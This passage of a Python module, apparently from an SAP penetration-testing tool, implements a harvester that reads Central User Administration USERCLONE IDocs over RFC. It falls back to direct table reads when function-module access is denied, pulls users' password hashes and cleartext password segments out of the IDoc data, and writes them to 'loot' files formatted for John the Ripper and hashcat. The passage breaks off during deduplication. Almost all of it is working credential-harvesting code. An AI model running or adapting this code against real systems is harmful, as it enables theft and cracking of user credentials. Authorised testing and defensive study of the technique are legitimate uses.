"""CUA IDoc hash harvester (issue #337).

In an SAP landscape running Central User Administration, the central
system distributes user-master changes to each managed child via
``MESTYP='USERCLONE'`` IDocs.  The ``E1BPLOGOND`` segment of each IDoc
carries the user's password-hash material for the clone/modify verbs
— BCODE, PASSCODE and (on CODVN>=H kernels) PWDSALTEDHASH — at fixed
offsets inside the IDoc's ``SDATA`` payload.

The historical precedent for this harvester is a public ABAP PoC,
kloris/SAP-Hash-Harvester, which selects from EDIDC/EDIDD and parses
the segments in-kernel.  This module ports that logic to Python so it
can be driven over authenticated RFC without requiring a developer
key, SE38, or RFC_ABAP_INSTALL_AND_RUN.

Two extraction routes:

  * **Route A — RFC** ``EDI_SEGMENTS_GET_ALL`` (function group
    SAPLEDI1).  One call per DOCNUM: the kernel hands back the full
    segment list (``IDOC_CONTAINERS``) with SDATA, HLEVEL, PSGNUM,
    SEGNUM.  Preferred because the kernel does the storage-schema
    lookup for us (the data lives in EDIDD on 4.6x, EDID4 on 7.x+,
    …) and because the auth boundary is ``S_RFC`` on SAPLEDI1 —
    different from Route B's ``S_TABU_NAM``.  Note: the historical
    ``IDOC_READ_COMPLETELY`` is no longer RFC-remote — SAP cleared
    the flag — so this module avoids it.

  * **Route B — direct** ``RFC_READ_TABLE`` on the IDoc data table:
    EDID4 on NetWeaver 7.0+, EDIDD on 4.6x and earlier (we probe
    once and pick the readable one).  SDATA is returned via
    ``USE_ET_DATA_4_RETURN='X'`` to bypass the 512-byte WA cap, and
    offsets are parsed client-side.  Used when Route A is denied by
    ``S_RFC`` on SAPLEDI1.  Needs ``S_TABU_NAM`` / ``S_TABU_DIS``
    (auth-group ``EC``) on EDID4 / EDIDD.

The parser is release-aware: on modern CODVN=H kernels the BCODE +
PASSCODE fields may be left blank (the master only populates
PWDSALTEDHASH), so the writer routes each non-empty hash to the right
JTR-format file.

No live SAP traffic in the import path: the RFC calls only fire when
:func:`harvest_cua_hashes` is invoked.
"""
from __future__ import annotations

import json
import logging
import os
import stat
from datetime import datetime, timezone
from typing import Callable, Optional

from sapmap_models import SAPNode, Credentials, Finding, Severity

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# E1BPLOGOND segment field layout (SAP release-stable since 4.6C — the BAPI
# segment definition is versioned and additions are append-only).
#
# Offsets are byte-counts into the segment's SDATA payload (character-safe
# because the data is ISO-8859-1 by convention and EDIDC's ``MESCODE`` /
# ``MESFCT`` carry the code page tag).  Widths come from BAPIBNAME /
# BAPIPWDCODE / BAPIPWDSALT structures in the kernel DDIC.
# ---------------------------------------------------------------------------

E1BPLOGOND_LAYOUT = {
    # offset, length
    "BCODE":          (53, 16),   # CODVN='B'  — single-DES hash of UPPER(pw)
    "CODVN":          (69, 1),    # Latest code version the master recorded
    "PASSCODE":       (70, 40),   # CODVN='F'/'G' — SHA-1 (hex, 40 chars)
    "CODVC":          (110, 1),   # Code version for PASSCODE
    "PWDSALTEDHASH":  (111, 255), # CODVN='H'/'I' — {x-is...} tagged + base64
    "CODVS":          (366, 1),   # Code version for PWDSALTEDHASH
}

# E1BPBNAME carries just the SAP user name at the start of SDATA.
E1BPBNAME_LAYOUT = {
    "BNAME": (0, 12),
}

# E1BPMETHOD — the verb the central system asked the child to perform.
# We only mine password material from CLONE/MODIFY; LOCK/UNLOCK/DELETE
# carry no secrets.
E1BPMETHOD_LAYOUT = {
    "METHOD": (0, 32),
}

_HARVESTABLE_METHODS = {"CLONE", "MODIFY"}

# Historical BCODE "no password set" sentinel — 16 '0' hex nibbles.
_BCODE_EMPTY = "0" * 16

# ---------------------------------------------------------------------------
# Loot layout
# ---------------------------------------------------------------------------

def _ts_utc() -> str:
    """Timestamp suffix for loot filenames.  UTC, second-precision,
    no colons so the filename is portable across filesystems."""
    return datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")


def _mode_0600(path: str) -> None:
    """Best-effort chmod 0600 — a shared-volume mount may forbid chmod,
    which must not break harvesting."""
    try:
        os.chmod(path, 0o600)
    except OSError:
        pass


def _write_jtr_file(path: str, lines: list) -> None:
    """Write ``lines`` to ``path`` LF-terminated, 0600.  ``lines`` are
    already fully-formed JTR records.  Skips the write entirely when
    ``lines`` is empty so we don't drop empty artifacts in the loot
    directory."""
    if not lines:
        return
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        for ln in lines:
            fh.write(ln.rstrip("\n") + "\n")
    _mode_0600(path)


def _write_jsonl_sidecar(path: str, records: list) -> None:
    if not records:
        return
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        for rec in records:
            fh.write(json.dumps(rec, sort_keys=True) + "\n")
    _mode_0600(path)


# ---------------------------------------------------------------------------
# JTR/hashcat record formatters
# ---------------------------------------------------------------------------

def _sapb_record(username: str, hex16: str) -> str:
    """JTR ``sapb`` / hashcat ``-m 7700``.

    Current (jumbo-JTR, hashcat 6+) format is ``USERNAME$HEX16`` with
    no space-padding on the username.  The 2014 ABAP reference uses
    12-char space-padding, which modern tools reject or strip — we
    emit unpadded directly."""
    return f"{username.upper()}${hex16.upper()}"


def _sapg_record(username: str, hex40: str) -> str:
    """JTR ``sapg`` / hashcat ``-m 7800``.  ``USERNAME$HEX40``."""
    return f"{username.upper()}${hex40.upper()}"


def _saph_record(username: str, tagged: str) -> str:
    """JTR ``saph`` — the tagged ``{x-is...}base64`` string IS the full
    hash record (JTR's saph parser detects the algorithm from the tag);
    the username↔hash correlation lives in the JSON sidecar.  We still
    prefix the username here so the cracker's output report names the
    owner; JTR tolerates a ``user:hash`` form and hashcat ``-m 10300``
    accepts the bare tagged form if the username line is stripped.

    Line format: ``USERNAME:TAGGED_HASH`` — operators who need the pure
    hashcat form run ``cut -d: -f2 <file>`` first."""
    return f"{username.upper()}:{tagged.strip()}"


# ---------------------------------------------------------------------------
# CUA role detection
# ---------------------------------------------------------------------------

def _detect_cua_role(node: SAPNode, creds: Credentials) -> tuple:
    """Return (role, extra) where role is 'central' | 'child' | 'standalone'
    and extra is a dict of role-specific context (central children list,
    child's master name, …).

    Probes:
      * ``USZBVSYS`` — rows exist → this system is a CUA central and
        rows name the children it manages.
      * ``EDIDC MESTYP='USERCLONE' AND DIRECT='2'`` — inbound USERCLONE
        rows → this system is a CUA child receiving from a master.
    """
    from sapmap_rfc import read_table

    extra = {"children": [], "master": ""}

    # Central detection
    try:
        rows = read_table(node, "USZBVSYS", fields=["SUBSYSTEM"],
                          max_rows=500, creds=creds, quiet=True)
        if rows:
            children = sorted({(r.get("SUBSYSTEM") or "").strip()
                                for r in rows
                                if (r.get("SUBSYSTEM") or "").strip()})
            extra["children"] = children
            return "central", extra
    except Exception as e:
        logger.debug(f"USZBVSYS probe on {node.sid} failed: {e}")

    # Child detection — one row is enough.  Ask for DOCNUM + SNDPRN so
    # we can surface the master's logical name.
    try:
        rows = read_table(node, "EDIDC",
                          fields=["DOCNUM", "SNDPRN"],
                          where="MESTYP = 'USERCLONE' AND DIRECT = '2'",
                          max_rows=1, creds=creds, quiet=True)
        if rows:
            extra["master"] = (rows[0].get("SNDPRN") or "").strip()
            return "child", extra
    except Exception as e:
        logger.debug(f"EDIDC child probe on {node.sid} failed: {e}")

    return "standalone", extra


# ---------------------------------------------------------------------------
# IDoc enumeration
# ---------------------------------------------------------------------------

def _enumerate_userclone_idocs(node: SAPNode, creds: Credentials,
                                max_idocs: int) -> list:
    """Return a list of dicts describing each USERCLONE IDoc, newest first.

    Fields returned: DOCNUM, DIRECT (1=outbound, 2=inbound), SNDPRN,
    RCVPRN, CREDAT (YYYYMMDD), CRETIM (HHMMSS).

    Paging: ``RFC_READ_TABLE`` has no LIMIT/OFFSET — we request
    ``ROWCOUNT`` and, if the total hits ``max_idocs``, stop (this is
    almost always a configuration bug in the operator's ``max_idocs``
    rather than a real landscape that generates >50k USERCLONE IDocs).
    """
    from sapmap_rfc import read_table

    rows = read_table(
        node, "EDIDC",
        fields=["DOCNUM", "DIRECT", "SNDPRN", "RCVPRN",
                "CREDAT", "CRETIM"],
        where="MESTYP = 'USERCLONE'",
        max_rows=max_idocs,
        creds=creds,
    )
    # Sort newest → oldest by CREDAT+CRETIM so dedup keeps the latest
    # hash per user.
    def _key(r):
        return ((r.get("CREDAT") or "").strip(),
                (r.get("CRETIM") or "").strip(),
                (r.get("DOCNUM") or "").strip())

    rows.sort(key=_key, reverse=True)
    return rows


# ---------------------------------------------------------------------------
# Segment-by-segment extraction — Route B (RFC_READ_TABLE on IDoc data)
#
# The IDoc data table has moved around across SAP releases:
#   * 4.0 – 4.6B/C :  EDIDD — transparent, readable via RFC_READ_TABLE.
#   * 7.0+        :  EDIDD becomes a DDIC structure; actual rows live
#                     in release-aware ``EDID4`` (transparent table with
#                     the same columns + one extra COUNTR for sequence).
# On a 7.x+ kernel RFC_READ_TABLE on ``EDIDD`` returns the DA/300
# ``TABLE_NOT_AVAILABLE`` ABAP application error — seen live on SB2
# (kernel 793).  We detect which table the release exposes on a single
# sample DOCNUM and use the winner for every batch.
# ---------------------------------------------------------------------------

_IDOC_DATA_TABLE_CANDIDATES = ("EDID4", "EDIDD")


def _detect_idoc_data_table(node: SAPNode, creds: Credentials,
                              sample_docnum: str) -> Optional[str]:
    """Return the first readable IDoc-data table name, or ``None``
    when neither exists on this release.

    Bypasses ``read_table`` so a ``TABLE_NOT_AVAILABLE`` ABAP
    exception on a release-wrong candidate surfaces here instead of
    being swallowed.  A successful call with 0 rows still counts as
    "exists" — what we need is that the kernel accepts the table
    name.
    """
    from sapmap_rfc import _get_connection
    # Move to the next candidate on ANY exception, not only on
    # TABLE_NOT_AVAILABLE.  A role that grants S_TABU_NAM on EDIDD
    # only (legacy roles that pre-date the 7.x EDID4 split) raises
    # AUTHORIZATION_FAILED on EDID4; if we return EDID4 anyway we
    # never try EDIDD and silently miss every harvestable hash.  Only
    # a SUCCESSFUL probe returns a table name; if every candidate
    # fails, return None and let the caller surface it.
    try:
        with _get_connection(node, creds) as conn:
            for table in _IDOC_DATA_TABLE_CANDIDATES:
                try:
                    conn.call(
                        "RFC_READ_TABLE",
                        QUERY_TABLE=table,
                        DELIMITER="|",
                        ROWCOUNT=1,
                        FIELDS=[{"FIELDNAME": "DOCNUM"}],
                        OPTIONS=[{"TEXT":
                                   f"DOCNUM = '{sample_docnum}'"}],
                    )
                    return table
                except Exception as e:
                    logger.debug(f"{table}@{node.sid} probe: {e}")
                    continue
    except Exception as e:
        logger.debug(f"_get_connection@{node.sid} probe failed: {e}")
    return None


def _read_idoc_segments_table(node: SAPNode, creds: Credentials,
                                docnums: list, segnam: str, table: str,
                                on_error: Optional[Callable[[str], None]]
                                = None) -> list:
    """Read IDoc-data rows for one segment type across a batch of
    DOCNUMs from ``table`` (``EDID4`` or ``EDIDD``).  Returns rows
    with full ``SDATA`` so the caller can parse offsets client-side.

    ``on_error`` is invoked with the first per-batch error message so
    denials and transport failures aren't swallowed silently.

    The ``long_strings=True`` / ET_DATA path lifts the 512-byte WA
    cap so the full CHAR(1000) ``SDATA`` comes back intact on kernels
    that honour the flag; kernels that don't fall through to ``DATA``
    with WA truncation, which still carries bytes 0..~500 — enough
    for our deepest needed offset (``CODVS`` at 366+1).
    """
    from sapmap_rfc import read_table

    out: list = []
    if not docnums:
        return out

    reported_error = False
    CHUNK = 50
    for i in range(0, len(docnums), CHUNK):
        batch = docnums[i:i + CHUNK]
        # IMPORTANT: build the IN-list with whitespace between tokens
        # so read_table's 72-char OPTIONS splitter can find safe
        # break points.  Without this, a comma-only join produces a
        # long whitespace-free run; the splitter falls back to a
        # hard-cut at byte 72 which lands INSIDE a quoted DOCNUM
        # literal.  SAP's kernel then concatenates the OPTIONS rows
        # with a single-space separator (documented behaviour that
        # read_table's AGR_1251 fix was written to exploit), yielding
        # a malformed WHERE and raising OPTION_NOT_VALID.  Spaces
        # around every comma give the splitter a break point every
        # ~20 chars and keep every token whole across row boundaries.
        in_list = " , ".join(f"'{d}'" for d in batch)
        where = f"SEGNAM = '{segnam}' AND DOCNUM IN ( {in_list} )"
        try:
            rows = read_table(
                node, table,
                fields=["DOCNUM", "SEGNUM", "PSGNUM", "HLEVEL", "SDATA"],
                where=where,
                max_rows=len(batch) * 50,  # ~50 segs per IDoc upper bound
                creds=creds,
                long_strings=True,
                quiet=True,
            )
            out.extend(rows or [])
        except Exception as e:
            logger.debug(f"{table} read on {node.sid} segment={segnam} "
                         f"chunk={i}: {e}")
            if on_error and not reported_error:
                try:
                    on_error(str(e))
                except Exception:
                    pass
                reported_error = True
            continue

    return out


def _probe_idoc_segment_names(node: SAPNode, creds: Credentials,
                               docnum: str, table: str) -> list:
    """Return the distinct ``SEGNAM`` values present on one IDoc,
    read from ``table`` (``EDID4`` or ``EDIDD``).

    Called for diagnostics when the E1BPLOGOND harvest returns zero
    rows despite USERCLONE IDocs being enumerated: the operator sees
    exactly which segments the kernel reports so they can tell a
    schema variant apart from an auth denial or a parser bug.  On
    error returns an empty list — the caller's own ``on_error`` on
    the main read already explained the denial.
    """
    from sapmap_rfc import read_table
    try:
        rows = read_table(
            node, table,
            fields=["SEGNAM"],
            where=f"DOCNUM = '{docnum}'",
            max_rows=200,
            creds=creds,
            quiet=True,
        )
        names = sorted({(r.get("SEGNAM") or "").strip()
                        for r in (rows or [])})
        return [n for n in names if n]
    except Exception:
        return []


# ---------------------------------------------------------------------------
# Segment-by-segment extraction — Route A (RFC-remote EDI_SEGMENTS_GET_ALL)
#
# Historically this module called ``IDOC_READ_COMPLETELY``, but SAP has
# since cleared that FM's "remote-callable" flag — every NetWeaver
# kernel we've probed returns ``CALL_FUNCTION_NOT_REMOTE`` and the only
# way to execute it is from an SE37 debug session.  The remote-callable
# replacement is ``EDI_SEGMENTS_GET_ALL`` (function group SAPLEDI1):
# one RFC call, DOCNUM in, segment list with full SDATA out — it is the
# same primitive WE19 / BD87 use internally.  Auth boundary: ``S_RFC``
# on ``SAPLEDI1`` (not ``S_TABU_NAM``, which Route B needs instead).
# ---------------------------------------------------------------------------

def _read_idoc_segments_via_bapi(node: SAPNode, creds: Credentials,
                                   docnum: str,
                                   conn: object = None) -> list:
    """Call the ``EDI_DOCUMENT_OPEN_FOR_READ`` →
    ``EDI_SEGMENTS_GET_ALL`` → ``EDI_DOCUMENT_CLOSE_READ`` chain on one
    DOCNUM.  Returns the ``IDOC_CONTAINERS`` list as-is — each row is
    a dict with SEGNAM, SDATA, HLEVEL, PSGNUM, SEGNUM etc. keys the
    kernel fills in.

    OPEN is mandatory before SEGMENTS_GET_ALL: without it the kernel
    returns ``DOCUMENT_NUMBER_INVALID`` because the IDoc isn't loaded
    into the work-process read context yet.  CLOSE releases the
    read-lock afterwards.  This is the WE19 / BD87 internal pattern.

    Function-module name is intentionally kept opaque to the caller
    (the helper is named ``_bapi`` from the historical BAPI path);
    switching the FM only affected this helper.

    Pass ``conn`` to reuse an open connection — the OPEN state is
    scoped to a single conversation, so the whole chain MUST execute
    on the same handle.  Omitting ``conn`` opens a fresh connection
    per call, which is fine for one-off reads but slow when iterating
    thousands of IDocs.

    Returns an empty list on BAPI deny / transport error; caller
    switches to Route B when every DOCNUM in a sample returns empty.
    """
    from sapmap_rfc import _get_connection

    def _chain(c) -> list:
        try:
            c.call("EDI_DOCUMENT_OPEN_FOR_READ",
                    DOCUMENT_NUMBER=str(docnum))
        except Exception as e:
            logger.debug(f"EDI_DOCUMENT_OPEN_FOR_READ on {node.sid} "
                         f"DOCNUM={docnum}: {e}")
            return []
        try:
            r = c.call("EDI_SEGMENTS_GET_ALL",
                        DOCUMENT_NUMBER=str(docnum))
            segs = list(r.get("IDOC_CONTAINERS") or [])
        except Exception as e:
            logger.debug(f"EDI_SEGMENTS_GET_ALL on {node.sid} "
                         f"DOCNUM={docnum}: {e}")
            segs = []
        try:
            c.call("EDI_DOCUMENT_CLOSE_READ",
                    DOCUMENT_NUMBER=str(docnum))
        except Exception as e:
            # CLOSE failure is non-fatal — the ABAP WP will release
            # the lock at conversation end anyway; log and continue.
            logger.debug(f"EDI_DOCUMENT_CLOSE_READ on {node.sid} "
                         f"DOCNUM={docnum}: {e}")
        return segs

    if conn is not None:
        return _chain(conn)
    try:
        with _get_connection(node, creds) as c:
            return _chain(c)
    except Exception as e:
        logger.debug(f"BAPI chain on {node.sid} DOCNUM={docnum}: {e}")
        return []


# ---------------------------------------------------------------------------
# Segment parsing — the actual bit-fiddling
# ---------------------------------------------------------------------------

def _slice(sdata: str, offset: int, length: int) -> str:
    """Return the offset..offset+length slice of SDATA, stripped.
    Out-of-range returns ``""`` cleanly."""
    if not sdata:
        return ""
    if offset >= len(sdata):
        return ""
    return sdata[offset:offset + length].rstrip()


def _parse_e1bplogond(sdata: str) -> dict:
    """Pull BCODE/CODVN/PASSCODE/PWDSALTEDHASH out of one segment's
    SDATA.  Returns a dict with keys ``bcode``, ``codvn``, ``passcode``,
    ``codvc``, ``pwdsaltedhash``, ``codvs`` — empty strings when the
    master left the field blank."""
    layout = E1BPLOGOND_LAYOUT
    bcode = _slice(sdata, *layout["BCODE"])
    codvn = _slice(sdata, *layout["CODVN"])
    passcode = _slice(sdata, *layout["PASSCODE"])
    codvc = _slice(sdata, *layout["CODVC"])
    pwdsalted = _slice(sdata, *layout["PWDSALTEDHASH"])
    codvs = _slice(sdata, *layout["CODVS"])

    # Width validation.  Without it, a kernel that returns a
    # truncated SDATA (short WA, missing ET_DATA) hands us partial
    # bytes — e.g. BCODE[53:60] when the WA cap landed at 60 — and
    # the partial would otherwise pass `bcode != _BCODE_EMPTY` and
    # land in the JTR file as a bogus 7-char hex record.
    #
    # BCODE is exactly 16 hex chars, PASSCODE is exactly 40 hex
    # chars.  PWDSALTEDHASH must have a complete tag — "{x-is...}" —
    # with content between {x-is and } (the version identifier) AND
    # at least one non-space char after } (the base64 digest + salt).
    # A truncation that lands before the closing } produces a
    # tag-only prefix we reject outright.
    bcode_valid = (len(bcode) == 16 and bcode != _BCODE_EMPTY)
    passcode_valid = (len(passcode) == 40 and set(passcode) != {"0"})
    pwdsalted_valid = False
    if pwdsalted.startswith("{x-is") and "}" in pwdsalted:
        close = pwdsalted.index("}")
        if close >= 5 and pwdsalted[close + 1:].strip():
            pwdsalted_valid = True
    return {
        "bcode":          bcode if bcode_valid else "",
        "codvn":          codvn,
        "passcode":       passcode if passcode_valid else "",
        "codvc":          codvc,
        "pwdsaltedhash":  pwdsalted if pwdsalted_valid else "",
        "codvs":          codvs,
    }


def _parse_e1bpbname(sdata: str) -> str:
    return _slice(sdata, *E1BPBNAME_LAYOUT["BNAME"])


def _parse_e1bpmethod(sdata: str) -> str:
    return _slice(sdata, *E1BPMETHOD_LAYOUT["METHOD"]).upper()


# ---------------------------------------------------------------------------
# Public entry point
# ---------------------------------------------------------------------------

def harvest_cua_hashes(node: SAPNode,
                        creds: Optional[Credentials] = None,
                        *,
                        progress_cb: Optional[Callable[[str], None]] = None,
                        max_idocs: int = 50_000,
                        prefer_bapi: bool = True) -> dict:
    """Harvest password hashes from USERCLONE IDocs on an ABAP node.

    Returns a result dict describing what was found and which loot
    files were written.  See module docstring for the extraction
    strategy.  Never raises on RFC-level denials — those populate the
    ``error`` key instead and the function returns normally.
    """
    def _log(msg: str) -> None:
        logger.info(msg)
        if progress_cb:
            try:
                progress_cb(msg)
            except Exception:
                pass
        print(msg)

    result = {
        "ok": False,
        "cua_role": "unknown",
        "idocs_scanned": 0,
        "users_extracted": 0,
        "bcode_count": 0,
        "passcode_count": 0,
        "pwdsaltedhash_count": 0,
        "cleartext_count": 0,
        "loot_paths": [],
        "error": "",
    }

    # ---- creds ----
    if creds is None:
        try:
            creds = node.best_credentials()  # type: ignore[attr-defined]
        except Exception:
            creds = None
    if creds is None:
        result["error"] = ("no verified RFC credential — "
                            "harvester needs S_TABU_NAM (or EDI1 S_RFC) "
                            "to read EDIDC/EDIDD")
        return result

    # max_idocs=0 means "no limit" in RFC_READ_TABLE — the OPPOSITE
    # of what a caller expecting a safe dry-run would want.  Treat
    # non-positive values as an operator error and bail cleanly.
    if max_idocs <= 0:
        result["error"] = (f"invalid max_idocs={max_idocs} "
                            f"(must be a positive integer)")
        return result

    # ---- role ----
    _log(f"[*] {node.sid}: Probing CUA role (USZBVSYS / EDIDC "
         f"MESTYP='USERCLONE')...")
    role, extra = _detect_cua_role(node, creds)
    result["cua_role"] = role
    if role == "central":
        _log(f"[+] {node.sid}: CUA central — manages "
             f"{len(extra.get('children') or [])} child system(s)")
    elif role == "child":
        master = extra.get("master") or "<unknown>"
        _log(f"[+] {node.sid}: CUA child of master {master}")
    else:
        _log(f"[*] {node.sid}: Not a CUA system — no USERCLONE IDocs "
             f"expected.  Harvest complete.")
        result["ok"] = True
        return result

    # ---- enumerate ----
    _log(f"[*] {node.sid}: Enumerating USERCLONE IDocs "
         f"(cap={max_idocs})...")
    idocs = _enumerate_userclone_idocs(node, creds, max_idocs)
    result["idocs_scanned"] = len(idocs)
    if not idocs:
        _log(f"[-] {node.sid}: 0 USERCLONE IDocs on this system — "
             f"nothing to harvest.")
        result["ok"] = True
        return result
    _log(f"[+] {node.sid}: {len(idocs)} USERCLONE IDocs found")

    docnums = [i["DOCNUM"] for i in idocs if i.get("DOCNUM")]
    if not docnums:
        _log(f"[-] {node.sid}: EDIDC returned {len(idocs)} row(s) "
             f"but none carry a DOCNUM — kernel/parser shape "
             f"mismatch.  Nothing to harvest.")
        result["ok"] = True
        return result

    # ---- extract segments: try BAPI first, then direct-table ----
    # Route A — RFC-remote ``EDI_SEGMENTS_GET_ALL`` (function group
    # SAPLEDI1).  This is the same primitive WE19/BD87 use internally,
    # and it is RFC-enabled on every NetWeaver kernel we have probed.
    # Auth boundary: ``S_RFC`` on ``SAPLEDI1``.
    # Route B (fallback) — direct RFC_READ_TABLE on EDID4 / EDIDD.
    # Auth boundary: ``S_TABU_NAM`` on auth-group ``EC``.
    # IDOC_READ_COMPLETELY, the historical BAPI, is no longer
    # RFC-remote (SAP cleared the flag), which is why Route A used to
    # fall back to Route B on any 7.x+ kernel.
    # Route A — one open connection, replayed OPEN/READ/CLOSE chain
    # for each DOCNUM.  SAPLEDI1's OPEN state is per-conversation, so
    # the whole chain must share the same handle; opening a fresh
    # connection per IDoc also makes the sample rate O(network RTT).
    from sapmap_rfc import _get_connection

    def _walk_bapi_segments(segs: list, dn: str) -> list:
        """Convert a BAPI segment list to USERCLONE records.  Walks
        in document order: each E1BPBNAME starts a new user record,
        subsequent METHOD / LOGOND attach to the current one.
        Handles both nested (parent-child) and flat (all HLEVEL=01
        siblings) CUA USERCLONE layouts."""
        recs = []
        current = None
        for seg in segs:
            nm = (seg.get("SEGNAM") or "").strip()
            sdata = seg.get("SDATA") or ""
            if nm == "E1BPBNAME":
                if current:
                    recs.append(current)
                current = {
                    "docnum": str(dn),
                    "username": _parse_e1bpbname(sdata),
                    "method": "",
                    "hashes": {},
                    "cleartext": "",
                }
            elif current is not None and nm == "E1BPMETHOD":
                current["method"] = _parse_e1bpmethod(sdata)
            elif current is not None and nm == "E1BPLOGOND":
                current["hashes"] = _parse_e1bplogond(sdata)
            elif (current is not None
                  and nm in ("E1XPASSWORD", "E1BPPWD")):
                current["cleartext"] = _slice(sdata, 0, 40)
        if current:
            recs.append(current)
        return recs

    use_bapi = False
    # Table the direct-table read actually used (EDID4, EDIDD, or
    # empty when Route A served the harvest).  Threaded into the
    # sidecar's "source" field so forensic audits see the real
    # primitive, not the historical FM name.
    data_table_used = ""
    userclone_records: list = []

    if prefer_bapi:
        # Try to collect all IDoc segments via Route A on a single
        # shared connection.  If the first 3 samples all return 0
        # segments, we treat the BAPI as denied and fall back to
        # Route B direct-table reads.
        bapi_segments_by_dn: dict = {}
        bapi_probe_hits = 0
        try:
            with _get_connection(node, creds) as conn:
                probe = docnums[: min(3, len(docnums))]
                for dn in probe:
                    segs = _read_idoc_segments_via_bapi(
                        node, creds, dn, conn=conn)
                    bapi_segments_by_dn[dn] = segs
                    if segs:
                        bapi_probe_hits += 1
                if bapi_probe_hits > 0:
                    use_bapi = True
                    _log(f"[*] {node.sid}: BAPI probe — "
                         f"EDI_SEGMENTS_GET_ALL OK")
                    # Continue harvesting the rest on this handle.
                    # Track consecutive-empty runs so that a dead /
                    # dropped conversation (gateway restart, NI
                    # timeout, keepalive miss) doesn't silently lose
                    # the tail of the DOCNUM list.  If we see many
                    # consecutive empties after the probe succeeded,
                    # log a diagnostic naming the stall point.
                    consec_empty = 0
                    stall_warned = False
                    STALL_THRESHOLD = 20
                    for dn in docnums:
                        if dn in bapi_segments_by_dn:
                            segs = bapi_segments_by_dn[dn]
                        else:
                            segs = _read_idoc_segments_via_bapi(
                                node, creds, dn, conn=conn)
                        if segs:
                            consec_empty = 0
                        else:
                            consec_empty += 1
                            if (consec_empty >= STALL_THRESHOLD
                                and not stall_warned):
                                _log(f"[-] {node.sid}: BAPI chain "
                                     f"returned empty on "
                                     f"{consec_empty} consecutive "
                                     f"DOCNUMs starting at {dn} — "
                                     f"likely dropped conversation; "
                                     f"tail may be incomplete")
                                stall_warned = True
                        userclone_records.extend(
                            _walk_bapi_segments(segs, dn))
                else:
                    _log(f"[*] {node.sid}: BAPI probe — "
                         f"EDI_SEGMENTS_GET_ALL empty / denied, "
                         f"falling back to direct-table read")
        except Exception as e:
            logger.debug(f"BAPI pass on {node.sid}: {e}")
            _log(f"[*] {node.sid}: BAPI probe — connection error, "
                 f"falling back to direct-table read")

    if not use_bapi:
        # Route B — direct-table read of EDID4 (modern) / EDIDD
        # (legacy).  One probe decides which table this kernel
        # exposes.  Three batched SEGNAM reads collect the segments
        # we need, each DOCNUM groups them into one USERCLONE record.
        sample_dn = docnums[0]
        data_table = _detect_idoc_data_table(node, creds, sample_dn)
        if data_table is None:
            _log(f"[-] {node.sid}: Neither EDID4 nor EDIDD is readable "
                 f"on this release — check S_TABU_NAM on auth-group "
                 f"'EC' for the current RFC user.")
            data_table = "EDID4"  # try anyway; errors will surface
        else:
            _log(f"[*] {node.sid}: Using {data_table} for IDoc segment "
                 f"reads")
        data_table_used = data_table

        route_b_errors: list = []

        def _collect_err(msg: str) -> None:
            route_b_errors.append(msg)

        # Read each segment type we care about, including the two
        # cleartext-password extension segments so Route B surfaces
        # the HIGH-severity finding that Route A surfaces.
        route_b_segnams = ["E1BPBNAME", "E1BPMETHOD", "E1BPLOGOND",
                            "E1XPASSWORD", "E1BPPWD"]
        all_rows: list = []
        for segnam in route_b_segnams:
            rows = _read_idoc_segments_table(
                node, creds, docnums, segnam, data_table,
                on_error=_collect_err)
            # Tag each row with its segnam so the merged walk can
            # dispatch on it without re-matching SEGNAM strings.
            for r in rows or []:
                r["_segnam"] = segnam
            all_rows.extend(rows or [])

        if route_b_errors:
            _log(f"[-] {node.sid}: {data_table} read error (first of "
                 f"{len(route_b_errors)}): "
                 f"{route_b_errors[0][:200]}")

        # Diagnostic: if we have IDocs but zero E1BPLOGOND rows came
        # back, list the segments the sample IDoc actually carries so
        # the operator can tell a schema variant / segment-rename
        # apart from an auth denial or a parser issue.
        logond_count = sum(1 for r in all_rows
                           if r.get("_segnam") == "E1BPLOGOND")
        if logond_count == 0 and docnums:
            seg_names = _probe_idoc_segment_names(
                node, creds, sample_dn, data_table)
            if seg_names:
                _log(f"[-] {node.sid}: No E1BPLOGOND rows harvested; "
                     f"IDoc {sample_dn} carries segments: "
                     f"{', '.join(seg_names)}")
            else:
                _log(f"[-] {node.sid}: No E1BPLOGOND rows harvested "
                     f"and {data_table} probe on IDoc {sample_dn} "
                     f"returned 0 rows — likely S_TABU_NAM / "
                     f"S_TABU_DIS denied on {data_table} "
                     f"(auth-group 'EC').")

        # Group every segment by DOCNUM and sort by SEGNUM so the
        # SAME in-document walker Route A uses can run over these
        # rows.  That gives Route A / Route B parity on: (i) flat
        # sibling vs nested CUA USERCLONE layouts, (ii) pack-mode
        # IDocs with N > 1 users (N records emitted), (iii) multiple
        # E1BPLOGOND per user (last-wins, matching Route A's plain
        # overwrite), (iv) E1XPASSWORD / E1BPPWD cleartext capture.
        by_dn: dict = {}
        for r in all_rows:
            by_dn.setdefault(r.get("DOCNUM", ""), []).append(r)
        for v in by_dn.values():
            v.sort(key=lambda r: (r.get("SEGNUM") or ""))

        for dn in docnums:
            segs = by_dn.get(dn, [])
            if not segs:
                continue
            # Shape each row the walker expects: a dict with SEGNAM
            # + SDATA keys.  Route-A segment dicts carry those from
            # EDI_SEGMENTS_GET_ALL's IDOC_CONTAINERS natively; our
            # table rows just need the alias.
            shaped = [{"SEGNAM": r.get("_segnam", ""),
                        "SDATA": r.get("SDATA") or ""}
                       for r in segs]
            userclone_records.extend(_walk_bapi_segments(shaped, dn))

    # ---- filter + dedupe ----
    # Keep only CLONE/MODIFY verbs (or unknown — we can't be sure the
    # BAPI probe saw a method segment and over-filtering hides work the
    # operator would want).
    def _accept(rec):
        if not rec.get("username"):
            return False
        m = rec.get("method") or ""
        if m and m not in _HARVESTABLE_METHODS:
            return False
        h = rec.get("hashes") or {}
        return bool(h.get("bcode") or h.get("passcode")
                    or h.get("pwdsaltedhash") or rec.get("cleartext"))

    filtered = [r for r in userclone_records if _accept(r)]
    _log(f"[+] {node.sid}: {len(filtered)} records with harvestable "
         f"password material")

    # Dedupe — (username, bcode, passcode, pwdsaltedhash).  Builds
    # "current" (first-seen per user, i.e. newest since IDocs were
    # sorted newest-first) and "history" (every distinct hash tuple).
    current_by_user: dict = {}
    history_lines: list = []
    seen_tuples: set = set()
    for rec in filtered:
        uname = rec["username"].upper()
        h = rec.get("hashes") or {}
        tup = (uname, h.get("bcode", ""), h.get("passcode", ""),
               h.get("pwdsaltedhash", ""))
        if tup in seen_tuples:
            continue
        seen_tuples.add(tup)
        if uname not in current_by_user:
            current_by_user[uname] = rec
